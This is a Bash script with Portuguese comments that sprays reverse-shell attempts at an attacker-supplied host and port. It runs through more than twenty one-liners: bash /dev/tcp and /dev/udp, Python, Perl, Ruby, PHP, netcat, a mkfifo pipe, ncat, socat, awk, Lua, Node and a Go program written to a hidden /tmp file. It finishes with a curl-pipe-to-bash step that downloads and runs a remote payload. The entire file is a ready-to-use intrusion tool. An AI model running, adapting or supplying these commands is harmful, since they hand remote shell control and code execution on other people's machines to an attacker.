#!/bin/bash
# Usage: ./revshell_spray.sh <LHOST> <LPORT>
# Tenta múltiplos métodos de reverse shell em sequência.
# Rode um listener (nc -lvnp <LPORT>) antes de executar.

LHOST="${1:?Usage: $0 <LHOST> <LPORT>}"
LPORT="${2:?Usage: $0 <LHOST> <LPORT>}"
DELAY=5  # segundos entre tentativas

log() { echo "[*] Tentando: $1"; }

# --- Bash ---

log "bash tcp /dev/tcp"
bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1 &
sleep $DELAY

log "bash tcp (variante read loop)"
0<&196; exec 196<>/dev/tcp/$LHOST/$LPORT; sh <&196 >&196 2>&196 &
sleep $DELAY

log "bash udp /dev/udp"
bash -i >& /dev/udp/$LHOST/$LPORT 0>&1 &
sleep $DELAY

# --- sh ---

log "sh -i"
sh -i >& /dev/tcp/$LHOST/$LPORT 0>&1 &
sleep $DELAY

# --- Python 3 ---

log "python3 socket"
python3 -c "import socket,subprocess,os;s=socket.socket();s.connect(('$LHOST',$LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])" &
sleep $DELAY

log "python3 pty"
python3 -c "import socket,os,pty;s=socket.socket();s.connect(('$LHOST',$LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn('/bin/bash')" &
sleep $DELAY

log "python3 subprocess"
python3 -c "import socket,subprocess;s=socket.socket();s.connect(('$LHOST',$LPORT));subprocess.call(['/bin/sh'],stdin=s,stdout=s,stderr=s)" &
sleep $DELAY

# --- Python 2 ---

log "python2 socket"
python -c "import socket,subprocess,os;s=socket.socket();s.connect(('$LHOST',$LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])" &
sleep $DELAY

# --- Perl ---

log "perl socket"
perl -e 'use Socket;$i="'"$LHOST"'";$p='"$LPORT"';socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");' &
sleep $DELAY

log "perl with /bin/sh"
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"'"$LHOST:$LPORT"'");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;' &
sleep $DELAY

# --- Ruby ---

log "ruby socket"
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("'"$LHOST"'",'"$LPORT"');while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end' &
sleep $DELAY

log "ruby socket (variante exec)"
ruby -rsocket -e 'c=TCPSocket.new("'"$LHOST"'",'"$LPORT"');$stdin.reopen(c);$stdout.reopen(c);$stderr.reopen(c);exec"/bin/sh -i"' &
sleep $DELAY

# --- PHP ---

log "php proc_open"
php -r '$sock=fsockopen("'"$LHOST"'",'"$LPORT"');$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);' &
sleep $DELAY

log "php exec"
php -r 'exec("/bin/bash -c '\''bash -i >& /dev/tcp/'"$LHOST"'/'"$LPORT"' 0>&1'\''");' &
sleep $DELAY

# --- Netcat (clássico com -e) ---

log "nc -e"
nc -e /bin/sh $LHOST $LPORT &
sleep $DELAY

log "nc -e bash"
nc -e /bin/bash $LHOST $LPORT &
sleep $DELAY

# --- Netcat (OpenBSD / sem -e, usando mkfifo) ---

log "nc mkfifo"
rm -f /tmp/.f; mkfifo /tmp/.f; cat /tmp/.f | /bin/sh -i 2>&1 | nc $LHOST $LPORT > /tmp/.f &
sleep $DELAY

# --- ncat ---

log "ncat"
ncat $LHOST $LPORT -e /bin/bash &
sleep $DELAY

# --- socat ---

log "socat tcp"
socat tcp-connect:$LHOST:$LPORT exec:/bin/sh,pty,stderr,setsid,sigint,sane &
sleep $DELAY

log "socat simples"
socat tcp-connect:$LHOST:$LPORT exec:bash,pty,stderr,setsid,sigint,sane &
sleep $DELAY

# --- Awk ---

log "awk"
awk 'BEGIN{s="/inet/tcp/0/'"$LHOST"'/'"$LPORT"'";for(;s|&getline c;close(c))while(c|getline)print|&s;close(s)}' &
sleep $DELAY

# --- Lua ---

log "lua"
lua -e "require('socket');require('os');t=socket.tcp();t:connect('$LHOST','$LPORT');os.execute('/bin/sh -i <&3 >&3 2>&3')" &
sleep $DELAY

# --- NodeJS ---

log "node"
node -e "var net=require('net'),cp=require('child_process'),sh=cp.spawn('/bin/sh',[]);var c=new net.Socket();c.connect($LPORT,'$LHOST',function(){c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);});" &
sleep $DELAY

# --- Golang ---

log "golang (se disponível)"
export RHOST=$LHOST; export RPORT=$LPORT
echo 'package main;import("net";"os/exec";"time");func main(){c,_:=net.Dial("tcp","'"$LHOST:$LPORT"'");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run();time.Sleep(0)}' > /tmp/.rev.go 2>/dev/null && go run /tmp/.rev.go &
sleep $DELAY

# --- curl/wget para baixar e executar payload secundário ---

log "curl|bash (fallback para payload externo se PAYLOAD_URL definida)"
if [[ -n "$PAYLOAD_URL" ]]; then
    curl -fsSL "$PAYLOAD_URL" | bash &
    sleep $DELAY
fi

echo "[!] Todas as tentativas foram disparadas. Verifique o listener."
